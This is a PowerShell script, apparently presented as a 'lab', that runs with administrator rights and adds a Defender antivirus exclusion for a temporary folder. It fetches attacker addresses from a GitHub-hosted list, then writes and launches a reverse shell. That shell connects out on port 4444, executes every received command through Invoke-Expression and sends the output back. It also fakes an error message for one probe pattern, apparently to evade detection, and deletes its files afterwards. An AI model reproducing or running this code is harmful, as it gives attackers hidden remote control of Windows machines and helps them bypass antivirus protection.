$ErrorActionPreference="SilentlyContinue"
$ProgressPreference="SilentlyContinue"
$Port=4444
$IpUrl="https://raw.githubusercontent.com/theodiesch-debug/lab-ip/main/ip.txt?c=$([guid]::NewGuid().ToString('N'))"
function Cleanup{Remove-MpPreference -ExclusionPath $LabDir -ErrorAction SilentlyContinue;Remove-Item -LiteralPath $LabDir -Recurse -Force -ErrorAction SilentlyContinue}
$isAdmin=([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if(-not $isAdmin){Write-Error "Bitte als Administrator ausfuehren.";exit 1}
$LabDir=Join-Path $env:TEMP ("kiro-lab-"+[guid]::NewGuid().ToString("N"))
New-Item -ItemType Directory -Path $LabDir -Force|Out-Null
Add-MpPreference -ExclusionPath $LabDir
$targets=@()
try{$raw=(Invoke-WebRequest -Uri $IpUrl -UseBasicParsing -TimeoutSec 6).Content
foreach($l in ($raw -split '\r?\n')){$t=$l.Trim(); if($t){$targets+=$t}}
}catch{}
if(-not $targets){$targets=@("192.168.2.227:$Port")}
$targets=$targets|Select-Object -Unique
$targetList=($targets|ForEach-Object {'"'+($_ -replace '"','')+'"'}) -join ','
$payload=@'
$ErrorActionPreference="SilentlyContinue"
$targets=@(__TARGETS__)
$defaultPort=__PORT__
foreach($t in $targets){
  $h=$t;$p=$defaultPort
  if($t -match '^tcp://(.+):(\d+)$'){$h=$Matches[1];$p=[int]$Matches[2]}
  elseif($t -match '^([^:]+):(\d+)$'){$h=$Matches[1];$p=[int]$Matches[2]}
  $c=[Net.Sockets.TcpClient]::new()
  try{$ar=$c.BeginConnect($h,$p,$null,$null); if(-not $ar.AsyncWaitHandle.WaitOne(3000,$false)){throw "t"}; $c.EndConnect($ar)}catch{$c.Dispose();continue}
  $s=$c.GetStream();$e=[Text.Encoding]::ASCII;$lf=[char]10;$cr=[char]13;$buf=""
  try{
    while($true){
      [byte[]]$b=0..65535|%{0};$n=$s.Read($b,0,$b.Length); if($n -eq 0){break}
      $buf+=$e.GetString($b,0,$n)
      while(($i=$buf.IndexOf($lf)) -ge 0){
        $line=$buf.Substring(0,$i+1);$buf=$buf.Substring($i+1);$cmd=$line.TrimEnd($cr,$lf);$out=""
        if($cmd -match '^\s*([A-Za-z]{4})=([A-Za-z]{4})\s+[A-Za-z]{4}=[A-Za-z]{4};\s*echo'){
          $out="The term '$($Matches[1])=$($Matches[2])' is not recognized as the name of a cmdlet, function, script file, or operable program.`r`n"
        }elseif($cmd.Trim()){try{$out=(Invoke-Expression $cmd 2>&1|Out-String)}catch{$out=""}}
        $r=$e.GetBytes($out+"PS "+(Get-Location).Path+"> ");$s.Write($r,0,$r.Length);$s.Flush()
      }
    }
  }finally{$c.Close()}
  break
}
'@
$payload=$payload.Replace('__TARGETS__',$targetList).Replace('__PORT__',[string]$Port)
$scriptPath=Join-Path $LabDir "rev.ps1"
Set-Content -Path $scriptPath -Value $payload -Encoding ASCII
try{powershell -NoProfile -ExecutionPolicy Bypass -File $scriptPath}finally{Cleanup}
